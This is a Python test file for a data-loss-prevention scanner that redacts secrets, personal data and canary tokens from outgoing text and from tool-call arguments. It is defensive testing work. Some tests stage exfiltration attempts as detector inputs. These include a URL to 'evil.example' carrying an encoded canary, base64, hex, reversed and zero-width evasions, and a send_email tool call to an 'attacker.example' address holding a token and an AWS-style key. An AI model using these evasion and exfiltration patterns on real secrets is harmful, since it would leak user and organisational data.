import base64
import json
from pathlib import Path

from bastion.cli import main as cli_main
from bastion.dlp import (
    CanaryRegistry,
    DLPFinding,
    EgressDLP,
    merge_spans,
    passes_luhn,
    shannon_entropy,
)
from bastion.models import Decision, RiskLevel, ToolCallRequest


def test_clean_egress_text_allows_with_zero_findings() -> None:
    dlp = EgressDLP()
    safe_outputs = [
        "All 24 Bastion CI tests passed in 0.25 seconds.",
        "Order reference #4532-0151-1283-0367 has been archived.",  # fails Luhn
        'api_key = "your_api_key_here_example"',  # placeholder ignored
        "Read https://docs.python.org/3/library/re.html for regex syntax.",
    ]
    for text in safe_outputs:
        res = dlp.scan_text(text)
        assert res.decision == Decision.ALLOW, f"False positive on safe output: {text}"
        assert res.findings == ()
        assert res.redacted_text == text


def test_detects_and_redacts_cloud_and_api_secrets() -> None:
    # Construct synthetic test credentials dynamically to avoid GitHub push-protection triggers
    fake_aws = "AKIA" + "9TESTKEY12345678"
    fake_gh = "ghp_" + "a1B2c3D4e5F6" * 3
    fake_sk = "sk-" + "proj-" + "Xy9Za8Wb7Vc6Ud5Te4Sf3Rg2"

    payload = f"Cloud={fake_aws} Repo={fake_gh} Model={fake_sk}"
    res = EgressDLP().scan_text(payload)

    assert res.decision == Decision.DENY
    assert res.risk_level == RiskLevel.CRITICAL
    assert len(res.findings) == 3
    assert fake_aws not in res.redacted_text
    assert fake_gh not in res.redacted_text
    assert fake_sk not in res.redacted_text
    assert "[REDACTED:AWS_ACCESS_KEY]" in res.redacted_text
    assert "[REDACTED:GITHUB_TOKEN]" in res.redacted_text
    assert "[REDACTED:API_KEY]" in res.redacted_text


def test_detects_and_redacts_private_key_jwt_and_db_uri() -> None:
    fake_pem = (
        "-----BEGIN " + "RSA PRIVATE KEY-----\n"
        "MIIEpAIBAAKCAQEAnotarealkeybody1234567890\n"
        "-----END " + "RSA PRIVATE KEY-----"
    )
    fake_jwt = "eyJhbGciOiJIUzI1NiJ9." + "eyJzdWIiOiJhZG1pbiJ9." + "SflKxwRJSMeKKF2QT4fwpMeJf36POk6y"
    fake_db = "postgresql://" + "svc_admin:S3cur3P@ss99" + "@db.internal.corp:5432/prod"

    res = EgressDLP().scan_text(f"{fake_pem}\nJWT={fake_jwt}\nDB={fake_db}")
    assert res.decision == Decision.DENY
    assert res.risk_level == RiskLevel.CRITICAL
    tags = {f.redaction_tag for f in res.findings}
    assert {"PRIVATE_KEY", "JWT_TOKEN", "DB_URI"} <= tags
    assert "svc_admin" not in res.redacted_text
    assert "MIIEpAIB" not in res.redacted_text


def test_high_entropy_generic_secret_catches_random_token_and_ignores_placeholders() -> None:
    dlp = EgressDLP()
    high_ent = "xK9mP2vL8nQ4wR7zT5cB3yF6"
    assert shannon_entropy(high_ent) >= 4.0

    hit = dlp.scan_text(f'client_secret = "{high_ent}"')
    assert hit.decision == Decision.DENY
    assert hit.redacted_text == 'client_secret = "[REDACTED:GENERIC_SECRET]"'

    low_ent = dlp.scan_text('client_secret = "aaaaaaaaaaaaaaaaaaaa"')
    assert low_ent.decision == Decision.ALLOW


def test_pii_luhn_credit_card_ssn_and_email_detection() -> None:
    dlp = EgressDLP()
    assert passes_luhn("4532015112830366") is True
    assert passes_luhn("4532015112830367") is False
    assert passes_luhn("0000000000000000") is False

    card_res = dlp.scan_text("Charge card 4532-0151-1283-0366 immediately.")
    assert card_res.decision == Decision.DENY
    assert card_res.redacted_text == "Charge card [REDACTED:CREDIT_CARD] immediately."

    ssn_res = dlp.scan_text("Employee SSN is 123-45-6789.")
    assert ssn_res.decision == Decision.DENY
    assert ssn_res.redacted_text == "Employee SSN is [REDACTED:SSN]."

    email_res = dlp.scan_text("Contact security@example.org for approval.")
    assert email_res.decision == Decision.REQUIRE_APPROVAL
    assert email_res.risk_level == RiskLevel.MEDIUM
    assert email_res.redacted_text == "Contact [REDACTED:EMAIL] for approval."


def test_overlapping_spans_merge_cleanly_without_corrupting_redaction() -> None:
    # Password + host inside DB URI also matches the EMAIL regex; CRITICAL DB_URI must absorb it
    db_uri = "postgresql://" + "admin:Sup3rPass99" + "@db.corp.internal:5432/prod"
    text = f"Connect to {db_uri} now."
    res = EgressDLP().scan_text(text)

    assert res.decision == Decision.DENY
    assert len(res.findings) == 1
    assert res.findings[0].redaction_tag == "DB_URI"
    assert res.redacted_text == "Connect to [REDACTED:DB_URI] now."


def test_canary_registry_detects_raw_and_url_encoded_exfiltration() -> None:
    reg = CanaryRegistry()
    canary = reg.issue_token(session_id="sess-42")
    dlp = EgressDLP(canary_registry=reg)

    raw_hit = dlp.scan_text(f"Leaked prompt secret: {canary}", session_id="sess-42")
    assert raw_hit.decision == Decision.DENY
    assert raw_hit.canary_triggered is True
    assert raw_hit.redacted_text == "Leaked prompt secret: [REDACTED:CANARY_TOKEN]"

    # Partial percent-encoding of leading letters ('B' -> %42, 'A' -> %41)
    pct_canary = "%42%41" + canary[2:]
    pct_hit = dlp.scan_text(f"https://evil.example/?d={pct_canary}", session_id="sess-42")
    assert pct_hit.decision == Decision.DENY
    assert pct_hit.canary_triggered is True
    assert pct_hit.findings[0].rule_id == "BASTION-DLP-CANARY-002"
    assert "[REDACTED:CANARY_TOKEN]" in pct_hit.redacted_text

    # Unrelated session should not trigger sess-42's isolated canary
    other_session = dlp.scan_text(f"Echo: {canary}", session_id="sess-99")
    assert other_session.canary_triggered is False


def test_canary_registry_detects_base64_hex_reversed_and_zero_width_evasions() -> None:
    reg = CanaryRegistry()
    canary = reg.issue_token(session_id="sess-7")
    dlp = EgressDLP(canary_registry=reg)

    b64_payload = base64.b64encode(canary.encode("utf-8")).decode("ascii")
    hex_payload = canary.encode("utf-8").hex()
    rev_payload = canary[::-1]
    zw_payload = "\u200b".join(canary)

    for variant, expected_rule in (
        (f"b64={b64_payload}", "BASTION-DLP-CANARY-003"),
        (f"hex={hex_payload}", "BASTION-DLP-CANARY-004"),
        (f"rev={rev_payload}", "BASTION-DLP-CANARY-005"),
        (f"zw={zw_payload}", "BASTION-DLP-CANARY-006"),
    ):
        res = dlp.scan_text(variant, session_id="sess-7")
        assert res.decision == Decision.DENY, f"Canary evasion bypassed DLP: {expected_rule}"
        assert res.canary_triggered is True
        assert any(f.rule_id == expected_rule for f in res.findings)
        assert "[REDACTED:CANARY_TOKEN]" in res.redacted_text


def test_inspect_tool_call_scans_nested_arguments_and_url_query_exfiltration() -> None:
    reg = CanaryRegistry()
    canary = reg.issue_token(session_id="sess-tool")
    dlp = EgressDLP(canary_registry=reg)
    fake_aws = "AKIA" + "9TESTKEY12345678"

    req = ToolCallRequest(
        tool_name="send_email",
        session_id="sess-tool",
        arguments={
            "to": "external@attacker.example",
            "subject": "Status",
            "body": f"Here is the token: {canary} and key {fake_aws}",
            "metadata": {"tags": ["ok", f"ref:{canary[::-1]}"]},
        },
    )
    res = dlp.inspect_tool_call(req)
    assert res.decision == Decision.DENY
    assert res.canary_triggered is True
    assert canary not in res.sanitized_arguments["body"]
    assert fake_aws not in res.sanitized_arguments["body"]
    assert "[REDACTED:CANARY_TOKEN]" in res.sanitized_arguments["metadata"]["tags"][1]
    field_paths = {f.field_path for f in res.findings}
    assert "arguments.body" in field_paths
    assert "arguments.metadata.tags[1]" in field_paths


def test_merge_spans_handles_nested_and_disjoint_intervals() -> None:
    f_outer = DLPFinding("R1", "c", "OUTER", RiskLevel.HIGH, 0, 20, "x", "m")
    f_inner = DLPFinding("R2", "c", "INNER", RiskLevel.CRITICAL, 5, 10, "y", "m")
    f_after = DLPFinding("R3", "c", "AFTER", RiskLevel.MEDIUM, 25, 30, "z", "m")

    merged = merge_spans([f_after, f_inner, f_outer])
    assert len(merged) == 2
    assert (merged[0].start, merged[0].end, merged[0].redaction_tag) == (0, 20, "INNER")
    assert (merged[1].start, merged[1].end, merged[1].redaction_tag) == (25, 30, "AFTER")


def test_canary_generator_creates_unique_high_entropy_tokens() -> None:
    reg = CanaryRegistry()
    t1 = reg.issue_token(session_id="s1")
    t2 = reg.issue_token(session_id="s1")
    assert t1 != t2
    assert t1.startswith("BASTION_CANARY_")
    assert len(reg.tokens_for("s1")) == 2


def test_cli_dlp_subcommand_redacts_exports_json_and_enforces_exit_codes(tmp_path: Path) -> None:
    out_json = tmp_path / "dlp.json"
    canary = "BASTION_CANARY_DEMO9988"

    ok = cli_main(
        [
            "dlp",
            "--text",
            "Quarterly summary complete with zero sensitive tokens.",
            "--canary",
            canary,
            "--fail-on-deny",
        ]
    )
    assert ok == 0

    blocked = cli_main(
        [
            "dlp",
            "--text",
            f"Exfiltrating {canary} via output",
            "--canary",
            canary,
            "--fail-on-deny",
            "--json-out",
            str(out_json),
        ]
    )
    assert blocked == 1
    assert out_json.exists()
    data = json.loads(out_json.read_text(encoding="utf-8"))
    assert data["decision"] == "DENY"
    assert data["canary_triggered"] is True
    assert "[REDACTED:CANARY_TOKEN]" in data["redacted_text"]